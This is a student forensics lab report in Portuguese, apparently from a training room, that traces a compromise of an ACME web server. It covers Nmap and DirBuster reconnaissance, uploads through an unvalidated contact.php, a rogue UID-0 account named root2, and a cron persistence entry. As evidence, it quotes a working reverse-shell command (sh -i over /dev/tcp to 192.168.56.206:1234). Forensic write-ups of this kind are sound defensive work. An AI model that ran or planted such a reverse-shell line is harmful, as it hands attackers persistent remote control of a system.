# Laboratório Avaliativo 1 — Auditoria de Logs e Forense em Servidores Linux

## Resumo

O servidor web da ACME Web Design foi comprometido. O IP `192.168.56.24` fez reconhecimento com as ferramentas Nmap e DirBuster, identificou a página `/contact.php` sem validação de ficheiros e usou-a para enviar um ficheiro malicioso. O atacante criou depois uma conta oculta (`root2`) com privilégios de root e configurou uma tarefa no `cron` que tenta abrir uma reverse shell a cada minuto para `192.168.56.206:1234`. Todas as horas abaixo estão em UTC, confirmado pelo timestamp `+0000` dos registos do Apache.

## Provas

### Parte 1 — Reconhecimento

**Comando:**
```bash
cut -d'"' -f6 access.log.1 | sort | uniq -c | sort -rn
```
**Resultado (resumo):**

7310 DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)
24 Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)
19 curl/7.74.0

**Leitura:** o servidor recebeu 7310 pedidos identificados como DirBuster e 24 como Nmap Scripting Engine. Estas duas ferramentas são usadas para reconhecimento e procura de páginas escondidas.

**Comando:**
```bash
grep -a "Nmap" access.log.1 | cut -d' ' -f1,4 | head -3
```
**Resultado:**

192.168.56.24 [20/Apr/2021:09:53:46

**Leitura:** o IP `192.168.56.24` começou a usar o Nmap às 09:53:46 UTC.

**Comando:**
```bash
grep -a "DirBuster" access.log.1 | cut -d' ' -f1,4 | head -3
```
**Resultado:**

192.168.56.24 [20/Apr/2021:09:55:23

**Leitura:** o mesmo IP começou a usar o DirBuster às 09:55:23 UTC, cerca de dois minutos depois do Nmap.

**Comando:**
```bash
grep -a "Nmap" access.log.1 | cut -d' ' -f7 | sort -u
```
**Resultado:**

/
/evox/about
/favicon.ico
/.git/HEAD
/HNAP1
/nmaplowercheck1618912425
/robots.txt
/sdk

**Leitura:** o caminho `/nmaplowercheck1618912425` denuncia a própria ferramenta Nmap, que usa este tipo de caminho para testar o servidor.

### Parte 2 — Ponto de entrada

**Comando:**
```bash
grep -a "POST" access.log.1 | cut -d' ' -f1,4,6,7,9
```
**Resultado:**

192.168.56.24 [20/Apr/2021:09:53:46 "POST / 200
192.168.56.24 [20/Apr/2021:09:53:46 "POST /sdk 404
192.168.56.24 [20/Apr/2021:09:57:40 "POST /contact.php 200
192.168.56.24 [20/Apr/2021:09:59:45 "POST /contact.php 200
192.168.56.24 [20/Apr/2021:09:59:53 "POST /contact.php 200

**Leitura:** o IP `192.168.56.24` enviou dados (POST) três vezes à página `/contact.php`, entre as 09:57:40 e as 09:59:53 UTC, todos com código 200 (sucesso).

**Comando:**
```bash
grep -ai "dirbuster" access.log.1 | grep '" 200 ' | cut -d' ' -f7 | sort -u
```
**Resultado (relevante):**

/contact.php
/resources/development/2021/docs/SECURITY.md

**Leitura:** o DirBuster encontrou a página `/contact.php` e um documento esquecido no servidor, `SECURITY.md`.

**Comando:**
```bash
curl http://127.0.0.1/resources/development/2021/docs/SECURITY.md
```
**Resultado:**

we have to really got to sort out the contact page theres NO validation whatsoever.
I can't belive we haven't been hacked yet - Fred.

**Leitura:** Fred, um colaborador da ACME, deixou um aviso esquecido no servidor a avisar que a página de contactos não tem qualquer validação de ficheiros enviados — exatamente a falha que o atacante explorou.

**Leitura adicional:** ao abrir `http://192.168.56.24/contact.php` no browser, confirma-se que esta é a página que permite aos visitantes enviar ficheiros, sem qualquer tipo de verificação.

### Parte 3 — Persistência

**Comando:**
```bash
cat /etc/crontab
```
**Resultado (linha relevante):**
root2 sh -i >& /dev/tcp/192.168.56.206/1234 0>&1
**Leitura:** esta linha corre a cada minuto (`* * * * *`), com a conta `root2`, e executa uma shell interativa (`sh -i`) que liga ao IP `192.168.56.206`, porta `1234`, redirecionando entrada e saída por essa ligação — uma *reverse shell*. Isto dá ao atacante acesso remoto e persistente ao servidor.

### Parte 4 — Conta suspeita

**Comando:**
```bash
awk -F: -v OFS=: '$3 == 0 { if ($2 != "x") $2="***"; print }' /etc/passwd
```
**Resultado:**

root:x:0:0:root:/root:/bin/bash
root2:***:0:0:root:/root:/bin/bash

**Leitura:** existem duas contas com UID 0 (privilégios totais de root): a original `root` e uma segunda, `root2`, criada pelo atacante. O campo da palavra-passe de `root2` não tem o `x` habitual, indicando que o hash está guardado diretamente no `/etc/passwd`, em vez do `/etc/shadow` — uma prática insegura e fora do padrão do sistema, sinal de manipulação.

**Nota:** a palavra-passe desta conta foi obtida com `john the ripper` a partir do hash, conforme pedido pela Tarefa 5 da sala. Por critério eliminatório do enunciado, a palavra-passe e o hash não são reproduzidos neste relatório.

## Linha temporal

| Hora (UTC) | IP | O que aconteceu | Prova |
|---|---|---|---|
| 09:53:46 | 192.168.56.24 | Reconhecimento com Nmap | `access.log.1` · `grep -a "Nmap"` |
| 09:53:46 | 192.168.56.24 | POST inicial a `/` e `/sdk` | `access.log.1` · `grep -a "POST"` |
| 09:55:23 | 192.168.56.24 | Procura de pastas e ficheiros com DirBuster | `access.log.1` · `grep -a "DirBuster"` |
| 09:57:40 – 09:59:53 | 192.168.56.24 | Envios (POST) para `/contact.php`, sem validação | `access.log.1` · `grep -a "POST"` |
| (não datável pelo cron) | root2 → 192.168.56.206:1234 | Persistência via reverse shell a cada minuto | `/etc/crontab` |
| (não datável pelo passwd) | root2 (UID 0) | Conta falsa com privilégios de root | `/etc/passwd` |

## Recomendações

1. Implementar validação rigorosa de tipo e conteúdo dos ficheiros aceites em `/contact.php`, e limitar o acesso de escrita dessa pasta.
2. Remover imediatamente a conta `root2` e a linha suspeita do `/etc/crontab`, e investigar se foram feitas outras alterações ao sistema no mesmo período.
3. Rever e remover do servidor documentos internos esquecidos, como o `SECURITY.md`, que podem revelar informação sensível a um atacante.
